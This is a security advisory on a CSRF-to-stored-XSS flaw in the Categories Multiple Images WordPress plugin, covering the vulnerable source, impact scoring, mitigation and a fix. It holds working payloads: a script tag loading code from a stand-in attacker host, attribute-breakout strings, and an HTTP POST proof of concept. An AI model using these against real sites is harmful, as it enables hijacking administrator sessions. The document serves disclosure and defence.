# Security Advisory — Cross-Site Request Forgery to Stored Cross-Site Scripting in Categories Multiple Images

**Internal ID:** RS-ADV-2026-022
**CVE:** pending (not assigned)
**Status:** draft for disclosure

---

## 1. Executive summary

The **Categories Multiple Images** WordPress plugin saves per-term image values straight from
`$_POST` into the options table with **no nonce verification and no input sanitization**, and later
renders those stored values **unescaped** into HTML attributes on the taxonomy term-edit screen. An
attacker who can manage terms (by default `manage_categories`, i.e. Editor and above), or who tricks
such a user into submitting a forged request (there is no nonce), can store a value like
`"><script>…</script>` that executes in the browser of any user who opens the term-edit page —
including an Administrator. This yields **persistent (stored) XSS in the wp-admin context** with a
secondary **CSRF** exposure on the save path.

---

## 2. Affected products

- **Product:** Categories Multiple Images (Binternet / Lior Broshi)
- **Analyzed version:** `1.0.0` — `master` @ commit `3201991` (2017-10-22; no tagged releases)
- **Component:** `categories-multiple-images/categories-multiple-images.php` — `save_taxonomy_images()` (hooked on `create_term` / `edit_term`) is the unsanitized store; `edit_texonomy_field()` is the unescaped output sink
- **Endpoint:** term add/edit submission in wp-admin (`POST` to `edit-tags.php` / `term.php` for any non-excluded taxonomy) carrying the fields `cmi_taxonomy_image1..N`; the stored value is reflected on the term-edit screen
- **Access vector:** network, authenticated (term-management capability) or via CSRF against such a user — https://github.com/Binternet/WordPress-Plugin-Categories-Multiple-Images

**Unaffected products/versions:** not assessed. The analysis was limited to the version above. Note
this is a distinct plugin from the similarly named "Categories Images" (`categories-images`).

---

## 3. Vulnerability description

The save handler trusts request data completely and the edit view echoes it without encoding:

```php
// categories-multiple-images.php

// Registered for every non-excluded taxonomy:
add_action( 'create_term', array( $this, 'save_taxonomy_images' ) );
add_action( 'edit_term',   array( $this, 'save_taxonomy_images' ) );

function save_taxonomy_images( $term_id ) {
    for ( $i = 1, $n = $this->settings['total_images']; $i <= $n; $i++ ) {
        // No wp_verify_nonce / check_admin_referer, no current_user_can,
        // no sanitize_* — raw $_POST stored verbatim.
        update_option( "cmi_taxonomy_image{$i}_{$term_id}", $_POST["cmi_taxonomy_image{$i}"] );
    }
}

function edit_texonomy_field( $taxonomy ) {
    $term_id = $taxonomy->term_id;
    for ( $i = 1, $n = $this->settings['total_images']; $i <= $n; $i++ ) {
        $image = get_option( "cmi_taxonomy_image{$i}_{$term_id}" );   // attacker-controlled
        $html .= '
            <tr class="form-field">
              <th ...><label>Image#'.$i.'</label></th>
              <td><img style="width:100%;" class="taxonomy-image" src="' . $image . '"/>   // unescaped (no esc_url)
              <br/><input type="text" name="cmi_taxonomy_image' . $i . '" value="'. $image.'" />  // unescaped (no esc_attr)
              ...</td>
            </tr>';
    }
    echo $html;   // stored XSS sink
}
```

- **Source:** `$_POST["cmi_taxonomy_image{$i}"]` — fully attacker-controlled free text (the UI
  supplies an image URL, but nothing constrains the value).
- **Store:** `update_option( "cmi_taxonomy_image{$i}_{$term_id}", … )` with the raw value (no
  `sanitize_text_field` / `esc_url_raw`).
- **Sink:** `edit_texonomy_field()` concatenates the stored value into both `src="…"` and `value="…"`
  attributes and `echo`s it. With no `esc_attr()` / `esc_url()`, a value such as
  `"><script>…</script>` or `x" onerror="…` breaks out of the attribute and injects script into the
  term-edit page, executed in the wp-admin session of whoever views it.
- **Missing controls:**
  - **No nonce / CSRF token:** neither `save_taxonomy_images()` nor any surrounding code calls
    `wp_verify_nonce()` / `check_admin_referer()`, and `add_taxonomy_field()` /
    `edit_texonomy_field()` emit no nonce field. The save therefore has no CSRF protection (CWE-352).
  - **No sanitization on store** (CWE-79 root cause, input side).
  - **No output encoding on render** (CWE-79 sink side): attributes are built by string concatenation.

**Required conditions:** the plugin active; an account able to create/edit terms (default
`manage_categories` → Editor+), **or** a logged-in such user induced to submit a forged request. The
payload fires when any user (e.g. an Administrator) subsequently opens the term's edit screen.

---

## 4. Impact (C/I/A)

- **Confidentiality (Low):** script running in the wp-admin context can read admin-page content,
  nonces, and session-scoped data visible to the victim.
- **Integrity (Low):** admin-context script can drive authenticated admin actions as the victim
  (e.g. create users, change content), subject to the actions reachable from the victim's role.
- **Availability (None assessed):** no direct availability impact.

Scope is **Changed**: injected script executes in the browser security context of a different user
(the viewing Administrator), beyond the component that stored it.

---

## 5. Classification

- **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation (Stored XSS); additional: CWE-352 — Cross-Site Request Forgery
- **CAPEC:** CAPEC-592 — Stored XSS; CAPEC-62 — Cross Site Request Forgery
- **CVSS v3.1 (base):** **5.4 (Medium)**
  `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`
  - *Scoring note:* `PR:L` reflects the default term-management capability (Editor+); `UI:R` because a
    victim must open the term-edit screen; Scope **Changed** for cross-context script execution. The
    missing nonce additionally enables a CSRF delivery path (a `PR:N/UI:R` reading) where the store is
    forced through a privileged victim. CVSS reflects the defect, not the plugin's (very small)
    install base — see §14.

---

## 6. Exploitation scenario

A user with term-management rights (or an attacker forging the request against such a user, since no
nonce is required) submits a category/term with
`cmi_taxonomy_image1 = "><script src=//lab-attacker/x.js></script>`. The plugin stores it verbatim
under `cmi_taxonomy_image1_<term_id>`. When an Administrator later opens that term's **Edit** screen,
`edit_texonomy_field()` echoes the value unescaped into the `src`/`value` attributes, and the script
runs in the Administrator's authenticated wp-admin session — enabling actions as that Administrator
(e.g. creating a new administrator account) within the limits of CSRF-free admin endpoints the script
can reach.

---

## 7. Technical evidence

- **Affected component:** `categories-multiple-images/categories-multiple-images.php` —
  `save_taxonomy_images()` (lines ~268–273, on `create_term`/`edit_term`), `edit_texonomy_field()`
  (lines ~281–309), hook registration (lines ~103–104).
- **Data flow:**
  - *Source:* `$_POST["cmi_taxonomy_image{$i}"]`.
  - *Missing sanitization:* stored verbatim via `update_option()`; no nonce/capability check on the handler.
  - *Sink:* `edit_texonomy_field()` → `$image = get_option(...)` → concatenated into `src="…"` and `value="…"` → `echo` (no `esc_attr`/`esc_url`).

**7.1. Confirmed by source review**
- `save_taxonomy_images()` writes `$_POST["cmi_taxonomy_image{$i}"]` directly to `update_option()` with no `sanitize_*`, no `wp_verify_nonce()` / `check_admin_referer()`, and no `current_user_can()` inside the handler.
- `edit_texonomy_field()` builds `<img ... src="'.$image.'">` and `<input ... value="'.$image.'">` from the stored option and `echo`s the result without `esc_attr()` / `esc_url()`.
- No nonce field is emitted by `add_taxonomy_field()` or `edit_texonomy_field()`, so the save path is CSRF-exposed.
- `get_attachment_id_from_url()` uses `$wpdb->prepare()` (not SQL-injectable); the option name is prefix-constrained (`cmi_taxonomy_image{i}_{term_id}` with bounded `$i`), so there is no arbitrary-option overwrite.

**7.2. Dynamic validation (benign, pending per-run)**
Not performed in this pass. A benign confirmation in an isolated lab is to save a term with
`cmi_taxonomy_image1` set to `"><img src=x onerror=console.log('CMI-XSS-MARKER')>`, then open the
term-edit screen and observe the marker fire in the browser console. No real payload, no third-party
systems.

---

## 8. Proof of concept (PoC)

In an authorized lab only:

1. Install WordPress with Categories Multiple Images active (default `cmi_total_images` ≥ 1).
2. As a user able to manage terms, edit any category and set **Image#1** to the benign marker:
   ```
   "><img src=x onerror=console.log('CMI-XSS-MARKER')>
   ```
   (equivalently, submit directly:)
   ```http
   POST /wp-admin/edit-tags.php?taxonomy=category HTTP/1.1
   Host: <target>
   Cookie: <authenticated session>
   Content-Type: application/x-www-form-urlencoded

   action=add-tag&tag-name=poc&taxonomy=category&cmi_taxonomy_image1=%22%3E%3Cimg%20src%3Dx%20onerror%3Dconsole.log('CMI-XSS-MARKER')%3E
   ```
3. Open the term's **Edit** screen (`term.php?taxonomy=category&tag_ID=<id>`).
4. **Verification:** the browser console prints `CMI-XSS-MARKER`, proving the stored value executes as
   script (the benign marker stands in for arbitrary JavaScript).

**CSRF note:** because no nonce is required, the same `cmi_taxonomy_image1` value can be delivered by
an auto-submitting cross-site form against a logged-in term manager — demonstrating the CSRF path
without weaponization.

**PoC limitations:** lab only; benign `console.log` marker only; no third-party systems, no live
payloads.

---

## 9. Reproduction steps

1. Deploy WordPress with Categories Multiple Images active.
2. Store the benign marker above in a term's Image#1 field (via the UI or the `POST` shown).
3. View the term-edit screen and confirm the marker executes.
4. Confirm no nonce was required on the save.

---

## 10. Mitigation

- **Sanitize on input:** store the value with `esc_url_raw()` (image URLs) or at minimum
  `sanitize_text_field()`; reject non-`http(s)` schemes.
- **Encode on output:** build the attributes with `esc_url()` for `src` and `esc_attr()` for the
  text input `value`.
- **Add CSRF protection:** emit a nonce field in the add/edit form and verify it in
  `save_taxonomy_images()` with `check_admin_referer()` / `wp_verify_nonce()`, and confirm
  `current_user_can()` for the taxonomy.
- Guard `$_POST["cmi_taxonomy_image{$i}"]` with `isset()` before use.

---

## 11. Fix

```php
function save_taxonomy_images( $term_id ) {
    if ( ! current_user_can( 'manage_categories' ) ) return;
    if ( ! isset( $_POST['cmi_nonce'] ) || ! wp_verify_nonce( $_POST['cmi_nonce'], 'cmi_save_' . $term_id ) ) return;

    for ( $i = 1, $n = $this->settings['total_images']; $i <= $n; $i++ ) {
        if ( ! isset( $_POST["cmi_taxonomy_image{$i}"] ) ) continue;
        $url = esc_url_raw( trim( wp_unslash( $_POST["cmi_taxonomy_image{$i}"] ) ) );  // sanitize on store
        update_option( "cmi_taxonomy_image{$i}_{$term_id}", $url );
    }
}

// On output:
$html .= '<img class="taxonomy-image" src="' . esc_url( $image ) . '"/>'
       . '<input type="text" name="cmi_taxonomy_image' . $i . '" value="' . esc_attr( $image ) . '" />';
```

---

## 12. Detection and indicators

- Option rows `cmi_taxonomy_image%_<term_id>` whose value contains `<`, `>`, `"`, or `on`-event / `script` substrings rather than a plain URL.
- Term add/edit `POST`s carrying `cmi_taxonomy_image1..N` without an accompanying plugin nonce.
- Unexpected admin-user creation or settings changes shortly after a term-edit page view.

---

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 2026-12-19 | Source identification, static analysis, CVE-absence check |
| 2026-12-19 | Stored XSS (unsanitized store + unescaped output) and missing nonce confirmed by source review |
| 2026-12-19 | Advisory drafting |
| 2026-12-19 | Vendor contact — public GitHub issue opened: Binternet/WordPress-Plugin-Categories-Multiple-Images#6 |
| _pending_ | Vendor confirmation |
| _pending_ | Fix availability |
| _pending_ | Public disclosure |

---

## 14. Vendor communication

- **Vendor:** Binternet / Lior Broshi
- **Intended channel:** GitHub issue on the project repository (the plugin ships no security.txt or SECURITY.md).
- **Status:** opened 2026-12-19 — https://github.com/Binternet/WordPress-Plugin-Categories-Multiple-Images/issues/6

> Footprint note: a small, low-popularity GitHub-primary plugin (last commit 2017, `Tested up to: 4.1`),
> so real-world exposure is limited. It is reported as an original, previously undocumented finding,
> distinct from the unrelated `categories-images` plugin.

---

## 15. Credits

The vulnerability was identified and reported by:

- **Researcher:** Kembolle Amilkar
- **Contact:** contato@kembolle.com.br
- **Profile:** https://github.com/Kembolle

---

## 16. References

- CWE-79: https://cwe.mitre.org/data/definitions/79.html
- CWE-352: https://cwe.mitre.org/data/definitions/352.html
- CAPEC-592: https://capec.mitre.org/data/definitions/592.html
- CVSS v3.1 calculator: https://www.first.org/cvss/calculator/3.1
- WordPress escaping (esc_attr / esc_url): https://developer.wordpress.org/apis/security/escaping/
- WordPress nonces: https://developer.wordpress.org/apis/security/nonces/
- Project: https://github.com/Binternet/WordPress-Plugin-Categories-Multiple-Images

---

## 17. Revision history

| Version | Date | Change |
|---------|------|--------|
| 1.0 | 2026-12-19 | Initial version (static analysis; CSRF → stored XSS) |

---

## 18. Legal notice

This advisory is for **educational and defensive** purposes. Any testing must be performed only in
an authorized, controlled lab environment against hosts the tester owns. It must not be used to
access systems or third-party data without explicit authorization.

---

## 19. Contact

- **Researcher:** Kembolle Amilkar / kembolle.com.br
